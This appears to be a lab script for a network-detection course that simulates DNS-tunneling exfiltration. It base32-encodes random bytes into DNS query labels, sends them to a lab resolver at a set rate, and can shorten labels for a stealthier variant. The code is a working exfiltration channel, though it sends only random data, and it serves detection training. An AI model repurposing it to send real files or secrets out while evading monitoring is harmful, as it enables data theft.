#!/usr/bin/env python3
# Copied from qth24/NDR commit feb2ed5 (sim/victim/dns_exfil.py) for the PVE
# lab. Local changes: --label sets the encoded label length so the D7
# dns_slow evasive variant can stay below 40 characters.
"""NDR lab (NT534) - DNS tunneling / exfiltration SIMULATION (victim side).

CHỈ LÀ MÔ PHỎNG CHO LAB NDR.
- Generates --size bytes of RANDOM data (os.urandom). No file on this machine
  is ever read.
- Encodes it as base32 (no '=' padding), splits it into labels of <= --label
  (default 50) chars
  and sends one DNS A query "<seq>-<chunk>.<domain>" per label straight to
  --server (UDP 53), at --rate queries per second. In the PVE lab --server is
  the internal resolver 10.77.0.30, which forwards the zone to CT 201. Replies
  are ignored; nothing received is executed.
- Only contacts the IP given with --server. Stops when all chunks are sent.
- No persistence: run by hand only (no service, cron or timer).
"""
import argparse
import base64
import hashlib
import ipaddress
import os
import random
import socket
import struct
import sys
import time

LABEL_MAX = 50
MAX_SIZE = 65536
DEFAULT_DOMAIN = "exfil.lab"


def dns_query(qname, qid):
    hdr = struct.pack(">HHHHHH", qid, 0x0100, 1, 0, 0, 0)    # RD=1, one question
    q = b"".join(bytes([len(p)]) + p.encode("ascii") for p in qname.split(".")) + b"\x00"
    return hdr + q + struct.pack(">HH", 1, 1)                 # A, IN


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--server", required=True, help="IP of the lab DNS server (Kali)")
    ap.add_argument("--domain", default=DEFAULT_DOMAIN)
    ap.add_argument("--size", type=int, default=4096)
    ap.add_argument("--rate", type=float, default=5.0, help="queries per second")
    ap.add_argument("--label", type=int, default=LABEL_MAX, help="base32 chars per query")
    a = ap.parse_args()
    server = str(ipaddress.ip_address(a.server))
    if not 0 < a.size <= MAX_SIZE:
        sys.exit(f"--size must be 1..{MAX_SIZE}")
    if not 0 < a.rate <= 50:
        sys.exit("--rate must be in (0, 50]")
    if not 8 <= a.label <= LABEL_MAX:
        sys.exit(f"--label must be in 8..{LABEL_MAX}")
    data = os.urandom(a.size)
    b32 = base64.b32encode(data).decode().rstrip("=").lower()
    chunks = [b32[i:i + a.label] for i in range(0, len(b32), a.label)]
    print(f"[sim] {a.size} random bytes sha256={hashlib.sha256(data).hexdigest()} "
          f"-> {len(chunks)} queries to {server}:53 under {a.domain} at {a.rate}/s", flush=True)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(0.5)
    answered = 0
    t_start = time.monotonic()
    for seq, chunk in enumerate(chunks):
        qname = f"{seq}-{chunk}.{a.domain}"
        s.sendto(dns_query(qname, random.randint(0, 0xFFFF)), (server, 53))
        try:
            s.recvfrom(512)
            answered += 1
        except socket.timeout:
            pass
        if seq % 20 == 0:
            print(f"{time.strftime('%H:%M:%S')} sent {seq + 1}/{len(chunks)} answered {answered}", flush=True)
        time.sleep(max(0.0, t_start + (seq + 1) / a.rate - time.monotonic()))
    print(f"[sim] done: {len(chunks)} queries sent, {answered} answered "
          f"({100 * answered / len(chunks):.0f}%)", flush=True)


if __name__ == "__main__":
    main()
